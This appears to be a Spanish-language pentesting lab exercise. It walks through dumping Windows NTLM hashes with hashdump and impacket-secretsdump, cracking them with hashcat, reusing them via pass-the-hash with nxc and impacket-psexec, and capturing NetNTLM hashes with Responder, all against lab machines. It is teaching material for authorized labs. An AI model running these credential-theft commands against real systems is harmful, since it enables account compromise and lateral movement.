# 🏋️ Ejercicio 04: Volcado y reutilización

**Tiempo:** 55 min · **Blanco:** sala de TryHackMe/HackTheBox de Windows o VM de laboratorio

> ⚖️ Volcado de credenciales y pass-the-hash solo en laboratorio o salas autorizadas.

---

## 🎯 Objetivo

Volcar hashes y reutilizarlos sin crackear.

## Paso 1: Volcar hashes locales

Con una sesión en un Windows de laboratorio:

```
# En Meterpreter (semana 13)
hashdump
# o con secretsdump de impacket
impacket-secretsdump administrador:'Password123'@192.168.56.X
```

**Responde:**
- ¿Obtuviste hashes NTLM? ¿De qué cuentas?

## Paso 2: Crackéalos (opcional)

```bash
hashcat -m 1000 -a 0 ntlm.txt /usr/share/wordlists/rockyou.txt
```

**Responde:**
- ¿Cayó alguno? ¿Por qué NTLM es tan rápido de crackear?

## Paso 3: Pass-the-hash

Sin crackear, usa el hash directamente:

```bash
nxc smb 192.168.56.X -u administrador -H <hash_ntlm>
impacket-psexec administrador@192.168.56.X -hashes :<hash_ntlm>
```

**Responde:**
- ¿Lograste acceso con el hash, sin la contraseña? ¿Por qué funciona con NTLM?

## Paso 4: Responder (red de laboratorio)

En una red de laboratorio con varias máquinas Windows:

```bash
sudo responder -I eth0
# Provoca una resolución de nombre fallida desde otra máquina
```

**Responde:**
- ¿Capturaste algún hash NetNTLM? ¿Qué harías con él (crackear o relay)?

## Paso 5: Documenta

**Responde:**
- Describe la cadena: compromiso → volcado → (crack o PtH) → acceso nuevo.

---

## ✅ Al terminar

- [ ] Volqué hashes NTLM
- [ ] Hice pass-the-hash sin crackear
- [ ] Capturé un hash con Responder (o entendí cómo)

[← Wordlists](03-wordlists.md) · [Proyecto →](../3-proyecto/proyecto-ataque-credenciales.md)